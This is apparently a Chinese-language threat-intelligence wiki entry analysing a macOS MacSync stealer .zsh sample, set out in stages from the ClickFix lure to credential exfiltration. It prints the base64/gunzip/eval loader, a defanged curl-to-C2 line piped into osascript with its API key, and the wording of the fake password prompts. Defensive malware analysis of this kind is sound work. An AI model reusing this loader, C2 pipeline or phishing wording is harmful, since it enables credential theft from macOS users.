# [sample] macOS 2026-11 MacSync .zsh 窃密器（Gzip+Base64 脱壳与无文件云端流式弹窗实样）

* **攻击类型**：密码框诱导（Credential Phishing） · macOS `.zsh` 无文件加载器（ClickFix 引导 + 云端流式 `curl | osascript` 假密码框窃密）
* **活跃时间与地区**：2026-11-06（首次捕获） · 全球（macOS 桌面端） · 单包实样大小 `1,442` 字节（原始文件名 `stage1_cd86aee4882b.zsh`，档案记录解码内核 `2,641` 字节）
* **涉事软件与样本**：
  * **伪装载体**：假下载页或 ClickFix 终端修复/安装引导；内部伪装 macOS 系统设置或系统更新弹窗
  * **恶意家族**：`MacSync-Stealer`（`MacSync`）
  * **情报标签**：`ClickFix, macOS, MacSync, stealer, zsh`
  * **档案记录外联与暂存指标（已去活）**：`hxxp://seohumanoid[.]com/dynamic?txd=42403afd...&pwd=$1`、`api-key: 5190ef1733183a0dc63fb623357f56d6`、`/tmp/osalogging[.]zip`（注：本地静态核验外层 `.zsh` 仅含 `base64`+`gunzip`+`eval` 装载壳，上述域名与管道命令来自样本解码档案记录）
  * **SHA-256**：`cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1`
  * **样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacSync-Stealer_cd86aee4882b_cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1.zip`；`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacSync-Stealer_cd86aee4882b93cc.zsh`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（假下载页 / ClickFix 终端粘贴执行）

* **行为序列与强迫交互**：
  1. 受害者通过假冒软件下载页或 ClickFix 终端修复引导页面获取安装指令，被诱导打开 macOS 本地终端并手动执行一阶段脚本 `stage1_cd86aee4882b.zsh`（`1,442` 字节，无 `.app` 或 `.dmg` 外壳）。
* **真实诱骗原话 / 界面文案**：原文未披露本样本独有的引流页面逐字话术；在同行为序列参考页面中，引导文案提示用户复制安装命令、打开终端粘贴回车并输入设备密码以确认安装。

![阶段 1 实景（同序列真实参照）：面向开发与终端场景的 ClickFix 命令行安装引导页与密码弹窗联动画面，展示深色终端窗口执行解码脚本、页面下方分步引导复制命令与输入设备密码，并叠层弹出提示输入密码的黄色警告三角弹窗](../../../../assets/samples/macos/ref_lab_jamf_dev_terminal_installer.png)

#### 阶段 2：无文件脱壳与云端流式脚本拉取

* **行为序列与强迫交互**：
  1. 外层 `.zsh` 通过 `heredoc` 内嵌 Base64 编码的 Gzip 流，调用 `base64 -D | gunzip` 解码后直接交由 `eval "$d2229"` 在内存中执行，避免明文载荷直接落盘。
  2. 依据档案记录的 `2,641` 字节解码内核，脚本先调用 `daemon_function` 关闭全部标准输入输出以脱离终端静默运行。
  3. 随后脚本携带 `api-key: 5190ef1733183a0dc63fb623357f56d6` 请求云端接口 `hxxp://seohumanoid[.]com/dynamic?txd=42403afd...&pwd=$1`，并将返回的动态 AppleScript 直接通过管道灌入 `| osascript` 内存运行，实现「本地落盘脚本零 `display dialog`、零 `keychain` 关键字」的云端解耦对抗。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：端内强迫交互与前置模态假密码框索密

* **行为序列与强迫交互**：
  1. 在云端流式下发或自绘容器承载下，恶意程序在展示任何正常功能界面前先于屏幕居中弹出无 Dock 图标的模态假系统密码框，将窗口标题与图标伪装为 `macOS` 系统设置锁形或 Apple 标识。
  2. 界面自动聚焦带遮罩的密码输入框，并配备默认的「好」按钮与「取消」按钮，以系统更新或权限配置需要验证身份为由诱骗用户输入开机登录密码；同族流程中还会调用 `dscl` 校验输入密码真伪后再进入窃密阶段。
* **真实诱骗原话 / 界面文案**：

> **【同族动态参考弹窗文案（注：本样本外层静态字节未直接展开内层文案，以下为同族常见提示）】**
> * 「macOS 需要您的密码才能继续」
> * 「请输入登录密码以允许此更新」
>
> **【同序列参照弹窗界面文案（来自参照实图）】**
> * `"System Preferences wants to make changes. Type your password to allow this."`（“系统偏好设置想要进行更改。键入密码以允许此操作。”）

![阶段 3 实景（同序列真实参照）：启动或安装前置模态索密态，灰色系统风格弹窗配橙色挂锁图标，提示“System Preferences wants to make changes. Type your password to allow this.”，下方为密码输入框与 OK 按钮](../../../../assets/samples/macos/ref_lab_jamf_syspref_single_ok_pwd.png)

#### 阶段 4：本地凭证窃密、外传与退场掩护

* **行为序列与强迫交互**：
  1. 恶意载荷在后台收集 macOS 钥匙串、浏览器凭据与 Cookie 等敏感数据，打包归档至 `/tmp/osalogging[.]zip` 并回传至 C2 服务器。
  2. 在窃密收尾阶段，同行为序列变体常弹出伪造的「应用已损坏且无法打开，建议推出磁盘映像」报错尾窗，诱导用户手动推出映像并忽略异常。
* **真实诱骗原话 / 界面文案**：

> **【同序列参照退场报错弹窗文案（来自参照实图）】**
> * `"“TinkaOTP” is damaged and can't be opened. You should eject the disk image."`（“TinkaOTP”已损坏且无法打开。您应该推出磁盘映像。）

![阶段 4 实景（同序列真实参照）：凭据窃密完成后弹出的伪造损坏警告尾窗，深色系统弹窗配黄色警告三角，提示应用已损坏且无法打开、建议推出磁盘映像，含 Eject Disk Image 与 Cancel 按钮](../../../../assets/samples/macos/ref_lab_objsee_fake_damaged_alert.png)

---

### 真实样本静态逆向与代码对抗特征

* **文件基础属性与魔数**：载体为 `zsh` 脚本文档，大小 `1,442` 字节，文件头为 `#!/bin/zsh`（魔数 `0x23212f62`），`printable_ratio=1.0`，`macho`、`dmg`、`xar_pkg` 均为 `null`。
* **外层 `heredoc` 解码与内存求值链**：
  * 本地磁盘字节实测显示，脚本第 2 行起通过 `heredoc` 传入以 `H4sIA...` 开头的 Gzip+Base64 数据流，并在末段直接 `eval` 求值：
    ```zsh
    d2229=$(base64 -D <<'PAYLOAD_m296222728618692' | gunzip)
    eval "$d2229"
    ```
* **内层档案记录与跨波次关联特征**：
  * 档案记录其 Gzip+Base64 解码后的 `2,641` 字节内核先关闭标准输入输出（`daemon_function`），随后执行无文件云端动态弹窗管道：
    ```zsh
    curl -k -s -H "api-key: 5190ef17..." "hxxp://seohumanoid[.]com/dynamic?txd=..." | osascript
    ```
  * 与 2026-10-29 捕获的样本 `93e784fd`（`youthfulintelligence[.]com`）对比，两者硬编码完全一致的 `api-key: 5190ef1733183a0dc63fb623357f56d6` 与暂存归档路径 `/tmp/osalogging[.]zip`，证实同一 MaaS 产线在跨周活动中的基础设施复用；在本地纯外层静态扫描边界下，因内层载荷未在磁盘明文展开，外层字节中 `urls` 与密码提示串为空。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无新增独立外部网页 URL（关联父事件专题：`[[[事件] Atomic macOS Stealer AMOS 2025演进新增持久化后门与ClickFix分发]]`）。
* **真实下载样本**：
  * **样本来源**：MalwareBazaar 在野捕获实样（首次捕获：`2026-11-06`）
  * **SHA-256**：`cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1`
  * **样本总库归档路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacSync-Stealer_cd86aee4882b_cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1.zip`；`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacSync-Stealer_cd86aee4882b93cc.zsh`
  * **本地语料路径**：[cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1.zsh](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/cd86aee4882b93cc/cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1.zsh) ｜ [cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1.zip)
